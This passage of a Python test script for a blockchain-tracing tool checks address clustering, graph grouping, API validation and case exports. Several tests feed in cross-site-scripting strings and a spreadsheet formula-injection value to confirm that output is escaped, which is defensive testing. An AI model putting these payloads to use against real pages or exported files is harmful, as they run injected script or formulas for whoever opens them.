    done141 = " ".join(run141.invoke(cli64.app, ["cluster", "S141", "--chain", "btc"], terminal_width=200).output.split())
    check("a closed cluster says complete", "complete: every member's history was read" in done141, done141[:500])
    lst141 = " ".join(run141.invoke(cli64.app, ["store", "clusters"], terminal_width=200).output.split())
    check("store clusters lists it", "S141" in lst141 and "common-input" in lst141 and "complete" in lst141, lst141)
    info141 = " ".join(run141.invoke(cli64.app, ["store", "info"]).output.split())
    check("store info counts clusters", "clusters stored : 1 (3 addresses" in info141, info141)

    def gone141(address, chain="btc", max_txs=None):
        raise bitcoin.BitcoinError("Address not found on the Bitcoin chain.")
    bitcoin.co_inputs = gone141
    bad141 = run141.invoke(cli64.app, ["cluster", "NOSUCH", "--chain", "btc"])
    check("a seed the explorer rejects is an error and stores nothing",
          bad141.exit_code == 1 and "Address not found" in bad141.output
          and store.cluster_id_of("btc", "common-input", "NOSUCH") is None, bad141.output)
    off141 = run141.invoke(cli64.app, ["--offline", "cluster", "NOSUCH", "--chain", "btc"])
    check("offline with no stored cluster says so", "offline: no stored cluster for this address" in off141.output)
finally:
    bitcoin.co_inputs, chains.OFFLINE = saved141
    labels._KNOWN.clear()
    store.clear()

# ---------------------------------------------------------------- clusters: web
section("142. /api/cluster and the Overview cluster card (add-clustering-engine 2.2)")
from chainrecon import webapp as webapp142
saved142 = (bitcoin.co_inputs, chains.OFFLINE)
SEED142 = "bc1q" + "s" * 38
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    G140.clear()
    G140[SEED142] = [link140(f"m{i}", [f"M142_{i}"]) for i in range(449)]
    bitcoin.co_inputs = co140
    client142 = webapp142.create_app().test_client()
    none142 = client142.get(f"/api/cluster?chain=btc&address={SEED142}").get_json()
    check("grow=0 with nothing stored: cluster null, nothing read", none142 == {"cluster": None, "note": None})
    g142 = client142.get(f"/api/cluster?chain=btc&address={SEED142}&grow=1").get_json()["cluster"]
    check("grow=1 grows once (5 reads, default address cap) and pages 200 members",
          g142["size"] == 450 and g142["reads"] == 5 and len(g142["members"]) == 200 and g142["offset"] == 0
          and g142["kind"] == "heuristic" and g142["method"] == "common-input" and not g142["complete"]
          and "max-reads" in g142["stop_codes"], str({k: g142[k] for k in ("size", "stop_codes")}))
    p142 = client142.get(f"/api/cluster?chain=btc&address={SEED142}&offset=400").get_json()["cluster"]
    check("offset=400 gives the last 50 of 450", len(p142["members"]) == 50 and p142["size"] == 450)
    for q142, why in ((f"chain=eth&address=0x{'1' * 40}", "EVM"), ("chain=btc&address=nope", "invalid address"),
                      (f"chain=btc&address={SEED142}&grow=2", "grow=2"),
                      (f"chain=btc&address={SEED142}&offset=-1", "negative offset")):
        r142 = client142.get("/api/cluster?" + q142)
        check(f"HTTP 400 for {why}", r142.status_code == 400, str(r142.status_code))
    r142 = client142.get(f"/api/cluster?chain=btc&address={SEED142}&grow=1&max_reads=500&max_addresses=10000")
    check("a request reads at most 5 histories and cannot raise the caps", r142.get_json()["cluster"]["reads"] == 5)
    check("below the address cap with unread members the page may grow it",
          r142.get_json()["cluster"]["can_grow"] is True)
    chains.OFFLINE = True
    off142 = client142.get(f"/api/cluster?chain=btc&address=bc1q{'z' * 38}&grow=1").get_json()
    check("offline with nothing stored: null with the offline note",
          off142 == {"cluster": None, "note": "offline: no stored cluster for this address"})
    st142 = client142.get(f"/api/cluster?chain=btc&address={SEED142}").get_json()["cluster"]
    check("offline a stored cluster is marked offline and offers no growth",
          st142["offline"] and st142["can_grow"] is False)
    chains.OFFLINE = False
finally:
    bitcoin.co_inputs, chains.OFFLINE = saved142
    store.clear()

html142 = (pathlib137.Path(webapp142.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
html100 = html142
check("the Overview asks /api/cluster only for Bitcoin, Litecoin and Dogecoin, and drops a late answer",
      "UTXO.includes(c)" in html142 and "const UTXO=['btc','ltc','doge'];" in html142
      and "if(seq!==inspectSeq) return;\n    $('#clusterCard').innerHTML=clusterHtml(r)" in html142)
defs142 = "\n".join(js_decl100(n) for n in ("esc", "short", "fmtTs", "card", "kv", "clusterHtml"))
EVIL142 = "<img src=x onerror=alert(1)>"
if node100 and "function clusterHtml(" in defs142:
    k142 = {"size": 3, "read": 1, "confidence": EVIL142, "confidence_reason": EVIL142, "complete": False,
            "stop_reason": "reaches " + EVIL142 + " (exchange) — not expanded", "labelled": 1, "unread": 1,
            "can_grow": True,
            "offline": False, "merged_from": [{"seed": EVIL142, "size": 2}], "as_of": 1750000000,
            "description": "addresses that co-sign inputs"}
    script142 = (defs142 + "\nprocess.stdout.write(JSON.stringify([clusterHtml({cluster:" + json100.dumps(k142) + "}),"
                 " clusterHtml({cluster:null,note:null}), clusterHtml({error:" + json100.dumps(EVIL142) + "})]));")
    out142 = sp100.run([node100, "-"], input=script142, capture_output=True, text=True, timeout=30)
    full142, empty142, err142 = json100.loads(out142.stdout) if out142.returncode == 0 else ["", "", ""]
    check("the cluster card shows hostile text escaped, never as markup",
          full142 and "<img" not in full142 + err142 and "&lt;img src=x onerror=alert(1)&gt;" in full142
          and "&lt;img" in err142, out142.stderr[:300] or full142[:300])
    check("an incomplete cluster card says why and offers Grow; nothing stored offers Find cluster",
          "incomplete: reaches" in full142 and 'id="clusterGo">Grow cluster' in full142
          and 'id="clusterGo">Find cluster' in empty142 and "no address gets a label or risk" in full142)
else:
    check("the cluster card escapes its text (node not found: source check only)",
          "esc(k.stop_reason" in defs142 and "esc(r.error)" in defs142)

# ---------------------------------------------------------------- graph facts
section("143. Graph facts: label, entity, risk, stored cluster; local only (add-graph-groups 1.1)")
from chainrecon import graphfacts
from chainrecon.fetchers import http as http143
saved143 = (http143.request_json, http143.requests.get)
def net143(*a, **k):
    raise AssertionError("network used")
http143.request_json = net143
http143.requests.get = net143
BN143 = "0x28c6c06298d514db089934071355e5743bf21d60"
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    cid143 = store.cluster_create("btc", "common-input", "S143", "{}", 1000)
    store.cluster_write(cid143, "btc", "common-input", {"confidence": "high", "complete": 0},
                        [{"address": f"M143_{i}", "distance": min(i, 1)} for i in range(10_000)])
    f143 = graphfacts.facts("eth", [BN143.upper().replace("0X", "0x"), BN143, "0x" + "9" * 40])
    fb143 = f143[BN143]
    check("an exchange address: type, entity binance, risk, no cluster on EVM",
          fb143["type"] == "exchange" and fb143["entity"]["id"] == "binance" and fb143["entity"]["how"] == "curated"
          and fb143["risk"] == 20 and fb143["cluster"] is None, str(fb143))
    check("a mixed-case EVM address is read in lower case and answered under its own spelling",
          len(f143) == 3 and f143[BN143.upper().replace("0X", "0x")]["entity"]["id"] == "binance")
    fu143 = f143["0x" + "9" * 40]
    check("an unknown address: unknown, no label, no entity, risk 0",
          fu143["type"] == "unknown" and fu143["label"] is None and fu143["entity"] is None and fu143["risk"] == 0,
          str(fu143))
    b143 = store.cluster_brief(cid143)
    check("cluster_brief: size and confidence without loading the 10,000 members",
          b143 == {"id": cid143, "chain": "btc", "method": "common-input", "seed": "S143", "size": 10_000,
                   "confidence": "high", "complete": False, "seed_entity": None}, str(b143))
    fc143 = graphfacts.facts("btc", ["M143_5", "M143_6", "1NoClusterNoClusterNoCluster1"])
    check("stored cluster members answer with the cluster; a non-member has none",
          fc143["M143_5"]["cluster"] == {"id": cid143, "size": 10_000, "confidence": "high", "complete": False,
                                         "method": "common-input", "seeded_from": None}
          and fc143["M143_6"]["cluster"]["id"] == cid143 and fc143["1NoClusterNoClusterNoCluster1"]["cluster"] is None,
          str(fc143))
    check("no request was made", True)
except AssertionError as e:
    check("no request was made", False, str(e))
finally:
    http143.request_json, http143.requests.get = saved143
    store.clear()

section("144. /api/graph-facts: cap, validation before reading, offline same answer (add-graph-groups 1.2)")
from chainrecon import webapp as webapp144
saved144 = (http143.request_json, http143.requests.get, chains.OFFLINE, graphfacts.one)
http143.request_json = http143.requests.get = net143
reads144 = []
def one144(address, chain, briefs=None):
    reads144.append(address)
    return saved144[3](address, chain, briefs)
graphfacts.one = one144
try:
    store.clear()
    M144 = [f"bc1q{c * 38}" for c in "abcd"]
    cid144 = store.cluster_create("btc", "common-input", M144[0], "{}", 1000)
    store.cluster_write(cid144, "btc", "common-input", {"confidence": "medium", "complete": 1},
                        [{"address": a, "distance": i} for i, a in enumerate(M144[:3])])
    c144 = webapp144.create_app().test_client()
    r144 = c144.get(f"/api/graph-facts?chain=btc&addresses={','.join(M144)},{M144[0]}").get_json()
    check("answers each distinct address once with its stored cluster",
          set(r144["facts"]) == set(M144) and r144["facts"][M144[1]]["cluster"]["size"] == 3
          and r144["facts"][M144[3]]["cluster"] is None and reads144.count(M144[0]) == 1 and "as_of" in r144,
          str(r144)[:300])
    q144 = f"/api/graph-facts?chain=eth&addresses={BN143}"
    on144 = c144.get(q144).get_json()
    chains.OFFLINE = True
    off144 = c144.get(q144).get_json()
    chains.OFFLINE = saved144[2]
    check("--offline gives the same answer", on144 == off144 and on144["facts"][BN143]["type"] == "exchange")
    reads144.clear()
    for q, why in ((",".join(f"0x{i:040x}" for i in range(101)), "101 addresses"),
                   (f"0x{'1' * 40},nope", "an invalid address"), ("", "no addresses")):
        r = c144.get("/api/graph-facts?chain=eth&addresses=" + q)
        check(f"HTTP 400 for {why}, nothing read", r.status_code == 400 and not reads144, str(r.get_json()))
    r = c144.get("/api/graph-facts?chain=eth&addresses=" + ",".join(f"0x{i:040x}" for i in range(101)))
    check("the cap is named", r.get_json()["error"] == "at most 100 addresses a request")
    r = c144.get(f"/api/graph-facts?chain=eth&addresses=0x{'1' * 40},nope")
    check("the bad address is named", r.get_json().get("address") == "nope")
    check("HTTP 400 for an unknown chain", c144.get("/api/graph-facts?chain=xyz&addresses=a").status_code == 400)
    check("HTTP 403 from another site",
          c144.get(q144, headers={"Sec-Fetch-Site": "cross-site"}).status_code == 403)
    check("no request was made", True)
except AssertionError as e:
    check("no request was made", False, str(e))
finally:
    http143.request_json, http143.requests.get, chains.OFFLINE, graphfacts.one = saved144
    store.clear()

section("145. Grouping drawn addresses by entity or cluster (add-graph-groups 1.3)")
from chainrecon import steptrace as st145
def g145():
    nodes = [{"id": "S", "root": True, "level": 0, "type": "unknown"}]
    nodes += [{"id": f"B{i}", "level": 1, "type": "exchange"} for i in range(7)]
    nodes += [{"id": "K1", "level": 1, "type": "exchange"}, {"id": "C1", "level": 2}, {"id": "C2", "level": 2},
              {"id": "summary:0:S:out:ETH", "sum": True, "type": "summary", "level": 1}]
    edges = [{"from": "S", "to": f"B{i}", "symbol": "ETH", "value": 1.5, "tx": 2, "usd": None,
              "rows": [{"key": f"r{i}a"}, {"key": f"r{i}b"}]} for i in range(7)]
    edges += [{"from": "B0", "to": "B1", "symbol": "ETH", "value": 0.1, "tx": 1, "rows": [{"key": "int"}]},
              {"from": "S", "to": "K1", "symbol": "ETH", "value": 3, "tx": 1, "rows": []},
              {"from": "K1", "to": "C1", "symbol": "ETH", "value": 1, "tx": 1, "rows": []},
              {"from": "S", "to": "summary:0:S:out:ETH", "symbol": "ETH", "value": 9, "tx": 9, "rows": []}]
    return {"nodes": nodes, "edges": edges, "symbol": "", "direction": "out"}
F145 = {f"B{i}": {"entity": {"id": "binance", "name": "Binance"}, "cluster": None} for i in range(7)}
F145["K1"] = {"entity": {"id": "kraken", "name": "Kraken"}, "cluster": None}
F145["S"] = {"entity": None, "cluster": {"id": 12, "size": 500, "confidence": "high", "complete": False,
                                          "method": "common-input"}}
for a in ("C1", "C2"):
    F145[a] = {"entity": None, "cluster": dict(F145["S"]["cluster"])}
F145["summary:0:S:out:ETH"] = {"entity": {"id": "binance", "name": "Binance"}}
e145 = st145.group_graph(g145(), F145, "entity", "eth", "S")
ids145 = [n["id"] for n in e145["nodes"]]
grp145 = next(n for n in e145["nodes"] if n["id"] == "group:entity:binance")
check("seven Binance addresses become one group node; Kraken alone and the summary stay",
      ids145 == ["S", "group:entity:binance", "K1", "C1", "C2", "summary:0:S:out:ETH"]
      and grp145["short"] == "Binance · 7 addresses" and grp145["group"]["members"] == [f"B{i}" for i in range(7)]
      and grp145["type"] == "exchange", str(ids145))
j145 = [e for e in e145["edges"] if e["to"] == "group:entity:binance"]
check("the seven arrows join into one with the summed value, count and rows",
      len(j145) == 1 and j145[0]["value"] == 10.5 and j145[0]["tx"] == 14 and len(j145[0]["rows"]) == 14
      and j145[0]["joined"] == 7, str(j145))
check("an arrow between members is not drawn and counts as internal",
      grp145["group"]["internal_tx"] == 1 and not any(e["from"] == e["to"] for e in e145["edges"])
      and len(e145["edges"]) == 4)
c145 = st145.group_graph(g145(), F145, "cluster", "btc", "S")
cg145 = next(n for n in c145["nodes"] if n.get("group"))
check("the seed stays alone in its cluster; the other members group with a heuristic label",
      "S" in [n["id"] for n in c145["nodes"]] and cg145["group"]["members"] == ["C1", "C2"]
      and cg145["short"] == "Cluster 12 · common-input, high · 2 of 500 on graph · incomplete · heuristic"
      and cg145["id"] == "group:cluster:btc:12", str(cg145))
u145 = st145.group_graph(g145(), F145, "entity", "eth", "S", ungrouped={"entity:binance"})
check("an ungrouped key is drawn separately", len(u145["nodes"]) == 12)
check("mode none, or no key with two members, leaves the graph as it is",
      st145.group_graph(g145(), F145, "none", "eth", "S") == g145()
      and st145.group_graph(g145(), {"K1": F145["K1"]}, "entity", "eth", "S") == g145())

section("146. Facts on nodes and Group by in the page: same groups as Python, text escaped, files unchanged (add-graph-groups 2.1, 2.2)")
html146 = open(os.path.join("src", "chainrecon", "web", "index.html"), encoding="utf-8").read()
html100 = html146
defs146 = "\n".join(js_decl100(n) for n in ("esc", "short", "fmtVal", "card", "kv", "pill", "clusterText", "groupKeyOf",
                                          "groupLabel", "groupGraph", "groupTitle", "groupHtml"))
def cmp146(g):
    return ([n["id"] for n in g["nodes"]], [n.get("short") for n in g["nodes"]],
            [n["group"]["members"] for n in g["nodes"] if n.get("group")],
            [n["group"]["internal_tx"] for n in g["nodes"] if n.get("group")],
            sorted((e["from"], e["to"], e.get("symbol"), round(float(e.get("value") or 0), 8), int(e.get("tx") or 0),
                    len(e.get("rows") or [])) for e in g["edges"]))
EVIL146 = "<img src=x onerror=alert(1)>"
if node100 and "function groupGraph(" in defs146:
    cases146 = [("entity", "eth", []), ("cluster", "btc", []), ("entity", "eth", ["entity:binance"]), ("none", "eth", [])]
    js146 = (defs146 + "\nconst G=" + json100.dumps(g145()) + ", F=new Map(Object.entries(" + json100.dumps(F145) + "));"
             "\nconst out=" + json100.dumps(cases146) + ".map(([m,c,u])=>groupGraph(JSON.parse(JSON.stringify(G)),F,m,c,'S',new Set(u)));"
             "\nconst ev={id:'group:entity:e',short:" + json100.dumps(EVIL146 + " · 2 addresses") + ",group:{key:'entity:e',kind:'entity',"
             "members:['A1','A2'],internal_tx:1,internal:[],entity:{id:'e',name:" + json100.dumps(EVIL146) + "},cluster:null}};"
             "\nconst raw={nodes:[{id:'A1',label:" + json100.dumps(EVIL146) + ",type:'exchange'},{id:'A2',type:'unknown'}],"
             "edges:[{from:'A1',to:'A2',value:1,tx:1,symbol:" + json100.dumps(EVIL146) + "}],symbol:''};"
             "\nprocess.stdout.write(JSON.stringify({out,html:groupHtml(ev,raw),title:groupTitle(ev)}));")
    r146 = sp100.run([node100, "-"], input=js146, capture_output=True, text=True, timeout=30)
    o146 = json100.loads(r146.stdout) if r146.returncode == 0 else {"out": [], "html": "", "title": ""}
    py146 = [st145.group_graph(g145(), F145, m, c, "S", set(u)) for m, c, u in cases146]
    check("the page's groupGraph gives the same groups, labels and joined arrows as steptrace.group_graph",
          len(o146["out"]) == 4 and all(cmp146(a) == cmp146(b) for a, b in zip(o146["out"], py146)),
          r146.stderr[:300] or str([cmp146(a) for a in o146["out"]])[:400])
    check("the group panel shows a hostile entity name, label and symbol as text",
          "<img" not in o146["html"] and o146["html"].count("&lt;img src=x onerror=alert(1)&gt;") >= 3
          and 'id="ungroup">Ungroup' in o146["html"] and "1 transfers between these addresses" in o146["html"],
          o146["html"][:400])
    check("the group tooltip is plain text naming the entity and internal transfers",
          o146["title"].startswith(EVIL146) and "1 transfers between them (not drawn)" in o146["title"])
else:
    check("the group panel escapes its text (node not found: source check only)",
          "esc(gr.entity.name" in defs146 and "esc(n.short)" in defs146)
show146, load146, save146 = js_decl100("showGraph"), js_decl100("loadFacts"), js_decl100("saveInvestigation")
check("showGraph draws the grouped graph and keeps the raw one for lookups",
      "renderGraph(groupGraph(g,facts,groupMode(),c,seed,UNGROUPED),g)" in show146
      and "lastGraph=raw||g; drawnGraph=g;" in html146)
check("facts are asked 100 a request from /api/graph-facts and kept in memory only",
      "FACTS_BATCH=100" in html146 and "/api/graph-facts?chain=" in load146
      and "FACTS" not in js_decl100("capRefusal") and "localStorage" not in load146)
check("the caps are counted on the graph before grouping",
      "journalGraph(J)" in js_decl100("capRefusal") and "groupGraph" not in js_decl100("capRefusal"))
check("node tooltips carry the entity and cluster line", "${factLine(n.id)}" in js_decl100("nodeTitle"))
check("a saved investigation holds no facts, groups or grouping mode",
      all(w not in save146 for w in ("FACTS", "UNGROUPED", "groupBy", "group")) and save146 != "", save146[:200])
check("the Group by control offers none, entity and cluster",
      'id="groupBy"' in html146 and all(f'<option value="{v}">' in html146 for v in ("none", "entity", "cluster")))

section("147. Exports carry entity, cluster, risk and summary nodes; CSV columns appended (add-graph-groups 3.1)")
from chainrecon import export as export147
import csv as csv147, io as io147
S147 = "0x" + "5" * 40
g147 = {"symbol": "ETH", "direction": "out", "nodes": [
            {"id": S147, "root": True, "level": 0, "type": "unknown", "label": "",
             "others": {"count": 17, "value": 12.5, "tx": 20, "usd": None}},
            {"id": BN143, "level": 1, "type": "exchange", "label": "Binance 14 (hot wallet)"}],
        "edges": [{"from": S147, "to": BN143, "value": 3.0, "tx": 2, "usd": None}]}
labels._KNOWN.clear()
labels._load()
gexf147 = export147.render(g147, "eth", "gexf")
check("GEXF: the Binance node has entity_id binance and risk 20",
      'for="entity_id" value="binance"' in gexf147 and 'for="risk" value="20"' in gexf147, gexf147[:200])
gml147 = export147.render(g147, "eth", "graphml")
check("GraphML: a summary node \"+17 recipients\" of kind summary with count, value and transfers",
      f'<node id="others:{S147}:out">' in gml147 and "+17 recipients" in gml147 and '<data key="n_count">17</data>' in gml147
      and '<data key="n_value">12.5</data>' in gml147 and '<data key="n_transfers">20</data>' in gml147)
rows147 = list(csv147.reader(io147.StringIO(export147.render(g147, "eth", "csv"))))
check("CSV: the first 16 columns keep their order and the new ones follow to_history_cut",
      rows147[0][:16] == ["from", "from_label", "from_kind", "to", "to_label", "to_kind", "amount", "symbol", "usd",
                          "transfers", "memo", "chain", "from_explorer", "to_explorer", "from_history_cut",
                          "to_history_cut"]
      and rows147[0][16:] == ["from_entity", "from_cluster", "from_risk", "to_entity", "to_cluster", "to_risk"], str(rows147[0]))
row147 = next(r for r in rows147[1:] if r[3] == BN143)
check("CSV: the edge to Binance has to_entity and to_risk 20", row147[19] == "binance" and row147[21] == "20", str(row147))
sum147 = next(r for r in rows147[1:] if r[5] == "summary")
check("CSV: the summary is one row whose other end is kind summary, \"+17 recipients\" (leading + neutralised), no explorer link",
      sum147[4] == "'+17 recipients" and sum147[13] == "" and sum147[9] == "20", str(sum147))
EVILF147 = {"entity": {"id": "=x", "name": '=HYPERLINK("http://x")'}, "cluster": {"id": 3, "confidence": "<b>"},
            "risk": 0, "risk_categories": [{"category": "scam"}]}
p147 = export147.prepare(g147, "eth", facts={BN143: EVILF147, S147: {}})
rows147 = list(csv147.reader(io147.StringIO(export147.to_csv(p147, "eth"))))
check("CSV: a formula in an entity name is neutralised", any(r[19] == "'=HYPERLINK(\"http://x\")" for r in rows147[1:]),
      str(rows147[1:]))
x147 = export147.to_graphml(p147, "eth") + export147.to_gexf(p147, "eth")
check("XML: entity name and cluster confidence escaped", "<b>" not in x147 and "&lt;b&gt;" in x147
      and "'=HYPERLINK(\"http://x\")'" in x147, "")
check("prepare is idempotent: a prepared graph gets no second summary",
      len(export147.prepare(p147, "eth")["nodes"]) == 3)

section("148. A saved step graph in the export shape: summaries, joined arrows, groups; same as the page (add-graph-groups 3.2)")
S148 = "0x" + "a" * 40
CPS148 = [f"0x{i:040x}" for i in range(1, 9)]
def row148(i, cp, v, sym="ETH", out=True):
    return {"key": f"k{i}", "hash": f"0x{i:064x}", "from": S148 if out else cp, "to": cp if out else S148,
            "value": v, "symbol": sym, "timestamp": 1700000000 + i, "counterparty": cp,
            "cp_type": "exchange" if i == 0 else "unknown", "cp_label": "Ex <b>" if i == 0 else None}
rows148 = [row148(i, cp, 10 - i) for i, cp in enumerate(CPS148)] + [row148(8, CPS148[0], 0.5)]
inv148 = {"chainrecon_steps": 2, "chain": "eth", "asset": "native", "seed": S148, "saved": "2026-11-25",
          "fanout": 5, "steps": [{"address": S148, "keys": [r["key"] for r in rows148], "edges": rows148}], "notes": {}}
f148 = st145.check_investigation(inv148)["file"]
t148 = st145.to_graph(f148)
ids148 = {n["id"] for n in t148["nodes"]}
sm148 = next(n for n in t148["nodes"] if n.get("sum"))
check("format 2: five counterparties drawn, three in one summary node with members, count, value",
      ids148 == {S148, *CPS148[:5], sm148["id"]} and sm148["members"] == sorted(CPS148[5:])
      and sm148["summary"]["count"] == 3 and sm148["summary"]["value"] == 12.0 and sm148["type"] == "summary",
      str(sorted(ids148)))
a148 = next(e for e in t148["edges"] if e["to"] == CPS148[0])
check("two transfers to one counterparty are one arrow with both rows; the row's label is used",
      a148["tx"] == 2 and a148["value"] == 10.5 and len(a148["rows"]) == 2
      and next(n for n in t148["nodes"] if n["id"] == CPS148[0])["label"] == "Ex <b>")
check("levels: the seed 0, its recipients 1", {n["id"]: n["level"] for n in t148["nodes"]}[CPS148[1]] == 1
      and next(n for n in t148["nodes"] if n["root"])["id"] == S148)
inv148b = dict(inv148, chainrecon_steps=1)
inv148b.pop("fanout")
t148b = st145.to_graph(st145.check_investigation(inv148b)["file"])
check("format 1 (fanout 20): all eight drawn, no summary", not any(n.get("sum") for n in t148b["nodes"])
      and len(t148b["nodes"]) == 9)
fx148 = {a: {"entity": {"id": "ex", "name": "Ex"}, "cluster": None, "type": "exchange", "label": "Ex"} for a in CPS148[:3]}
gr148 = st145.to_graph(f148, fx148, "entity")
check("grouped by entity: three members become one group node in the export shape",
      sum(1 for n in gr148["nodes"] if n.get("group")) == 1 and len(gr148["nodes"]) == len(t148["nodes"]) - 2)
x148 = export147.render(gr148, "eth", "graphml")
check("the exporters take it: summary members and group members as attributes",
      '<data key="n_members">' in x148 and '<data key="n_kind">summary</data>' in x148 and "Ex · 3 addresses" in x148)
if node100:
    defs148 = "\n".join(js_decl100(n) for n in ("short", "drawnSet", "autoSummaries", "journalGraph"))
    js148 = (defs148 + "\nconst LIMITS={nodes:300,transfers:3000,fanout:20};\nconst g=journalGraph(" + json100.dumps(dict(f148, notes={}))
             + ");\nprocess.stdout.write(JSON.stringify({n:g.nodes.map(x=>[x.id,x.level]),e:g.edges.map(x=>[x.from,x.to,x.symbol,x.value,x.tx])}));")
    r148 = sp100.run([node100, "-"], input=js148, capture_output=True, text=True, timeout=30)
    o148 = json100.loads(r148.stdout) if r148.returncode == 0 else {"n": [], "e": []}
    check("the page's journalGraph and steptrace.to_graph draw the same nodes, levels and arrows",
          sorted(map(tuple, o148["n"])) == sorted((n["id"], n["level"]) for n in t148["nodes"])
          and sorted(map(tuple, o148["e"])) == sorted((e["from"], e["to"], e["symbol"], e["value"], e["tx"])
                                                      for e in t148["edges"]), r148.stderr[:300] or str(o148)[:300])

section("149. case export: HTML and JSON with the step graphs, escaped, capped, offline, nothing written on error (add-graph-groups 4.1)")
from chainrecon import casefile as cf149
import re as re149
tmp149 = Path110(tempfile110.mkdtemp(prefix="cr149-"))
saved149 = (case110.CASES_DIR, http143.request_json, http143.requests.get, chains.OFFLINE)
EVIL149 = "<script>alert(1)</script>"
try:
    case110.CASES_DIR = tmp149 / "cases"
    http143.request_json = http143.requests.get = net143
    case110.new("theft", note="victim says " + EVIL149)
    case110.add("theft", BN143, "eth", role="exchange", note=EVIL149)
    inv149 = json100.loads(json100.dumps(inv148))
    inv149["notes"] = {CPS148[1]: EVIL149}
    inv149["steps"][0]["edges"][2]["symbol"] = inv149["steps"][0]["edges"][3]["symbol"] = "ETH"
    (tmp149 / "g1.json").write_text(json100.dumps(inv149), encoding="utf-8")
    big149 = [row148(i, f"0x{(i % 40) + 100:040x}", 1.0) for i in range(2500)]
    for i, r in enumerate(big149):
        r["key"] = f"b{i}"
    inv149b = dict(inv148, fanout=20, steps=[{"address": S148, "keys": [r["key"] for r in big149], "edges": big149}])
    (tmp149 / "g2.json").write_text(json100.dumps(inv149b), encoding="utf-8")
    case110.add_graph("theft", str(tmp149 / "g1.json"), title="first hop " + EVIL149)
    case110.add_graph("theft", str(tmp149 / "g2.json"))
    out149 = tmp149 / "out"
    r149 = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--out", str(out149)])
    html149 = (out149 / "theft-case.html").read_text(encoding="utf-8") if (out149 / "theft-case.html").exists() else ""
    js149 = json100.loads((out149 / "theft-case.json").read_text(encoding="utf-8")) if html149 else {}
    check("case export writes theft-case.html and theft-case.json and prints the paths",
          r149.exit_code == 0 and html149 and "theft-case.html" in "".join(r149.output.split())
          and "theft-case.json" in "".join(r149.output.split()),
          r149.output[-400:])
    check("both graphs are in the file: drawings, a summary, the transfers",
          html149.count("<svg") == 2 and "Graph 1" in html149 and "Graph 2" in html149
          and "+3 addresses" in html149 and len(js149.get("graphs", [])) == 2, "")
    check("the case's addresses carry label, entity and risk", "Binance 14 (hot wallet)" in html149
          and ">binance<" in html149 and js149["case"]["addresses"][0]["facts"]["risk"] == 20)
    body149 = html149[:html149.rfind("<script type='application/json'")]
    check("hostile notes and titles are text; no script but the inert JSON block",
          "<script" not in body149 and "&lt;script&gt;alert(1)&lt;/script&gt;" in body149
          and html149.count("<script") == 1 and "Content-Security-Policy" in html149)
    check("2500 transfers: 1000 listed, the rest named in the JSON",
          "1500 more transfers in theft-case.json" in html149 and len(js149["graphs"][1]["rows"]) == 2500)
    digest149 = re149.search(r"SHA-256 of the JSON: <span class='mono'>([0-9a-f]{64})", html149)
    check("the HTML prints the SHA-256 of the JSON file next to it",
          bool(digest149) and digest149.group(1) == __import__("hashlib").sha256(
              (out149 / "theft-case.json").read_bytes()).hexdigest())
    check("the file states the date of the labels and that nothing was fetched",
          "labels, entities and clusters as on this machine on" in html149 and "Nothing was fetched" in html149)
    chains.OFFLINE = True
    off149 = tmp149 / "off"
    r149o = CliRunner().invoke(cli110.app, ["--offline", "case", "export", "theft", "--out", str(off149)])
    chains.OFFLINE = saved149[3]
    j1, j2 = (json100.loads(p.read_text(encoding="utf-8")) for p in (out149 / "theft-case.json", off149 / "theft-case.json"))
    j1.pop("generated"); j2.pop("generated")
    check("--offline writes the same file", r149o.exit_code == 0 and j1 == j2, r149o.output[-200:])
    r149g = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--graph", "7", "--out", str(tmp149 / "none")])
    check("an unknown graph number fails naming it and writes nothing",
          r149g.exit_code == 1 and "graph 7" in r149g.output and not (tmp149 / "none").exists(), r149g.output)
    c149 = case110.load("theft")
    c149["graphs"][0]["graph"]["steps"][0]["edges"] = [dict(c149["graphs"][0]["graph"]["steps"][0]["edges"][0])
                                                      for _ in range(3)]
    case110.save(c149)
    r149b = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--out", str(tmp149 / "bad")])
    check("a stored graph edited by hand fails the checks again and nothing is written",
          r149b.exit_code == 1 and "graph 1" in r149b.output and not (tmp149 / "bad").exists(), r149b.output)
    g149 = cf149.collect("theft", [2], "none")["graphs"][0]
    check("graph 2 alone: the seed and its 40 counterparties drawn (fanout 20 per step: 20 and one summary)",
          len([n for n in g149["drawn"]["nodes"] if not n.get("sum")]) == 21
          and sum(1 for n in g149["drawn"]["nodes"] if n.get("sum")) == 1, str(len(g149["drawn"]["nodes"])))
    check("no request was made", True)
except AssertionError as e:
    check("no request was made", False, str(e))
finally:
    case110.CASES_DIR, http143.request_json, http143.requests.get, chains.OFFLINE = saved149

section("150. case export PDF: text and shapes, large graphs listed, a missing extra said (add-graph-groups 4.2)")
from chainrecon import pdf as pdf150
tmp150 = Path110(tempfile110.mkdtemp(prefix="cr150-"))
saved150 = (case110.CASES_DIR, pdf150.document, pdf150.available, cf149._pdf_graph)
LOG150, DRAWN150 = [], []
def doc150(title):
    p = saved150[1](title)
    orig = p.multi_cell
    def mc(w, h, text="", *a, **k):
        LOG150.append(str(text) + (" [markdown]" if k.get("markdown") else ""))
        return orig(w, h, text, *a, **k)
    p.multi_cell = mc
    return p
try:
    case110.CASES_DIR = tmp150 / "cases"
    case110.new("big")
    rows150 = []
    for j, sym in enumerate(("ETH", "USDT", "USDC", "DAI")):
        for i in range(100):
            r = row148(j * 100 + i, f"0x{j * 1000 + i + 1:040x}", 1.0 + i, sym)
            r["key"] = f"p{j}_{i}"
            rows150.append(r)
    inv150 = dict(inv148, fanout=100, steps=[{"address": S148, "keys": [r["key"] for r in rows150], "edges": rows150}])
    (tmp150 / "big.json").write_text(json100.dumps(inv150), encoding="utf-8")
    case110.add_graph("big", str(tmp150 / "big.json"))
    (tmp150 / "small.json").write_text(json100.dumps(inv148), encoding="utf-8")
    case110.add_graph("big", str(tmp150 / "small.json"))
    if pdf150.available():
        pdf150.document = doc150
        cf149._pdf_graph = lambda p, g: (DRAWN150.append(len(g["nodes"])), saved150[3](p, g))
        r150 = cf149.write("big", tmp150 / "out")
        pdf_p150 = tmp150 / "out" / "big-case.pdf"
        check("the PDF is written next to the HTML and JSON",
              pdf_p150.exists() and pdf_p150.read_bytes()[:5] == b"%PDF-" and r150["pdf_note"] == "", r150["pdf_note"])
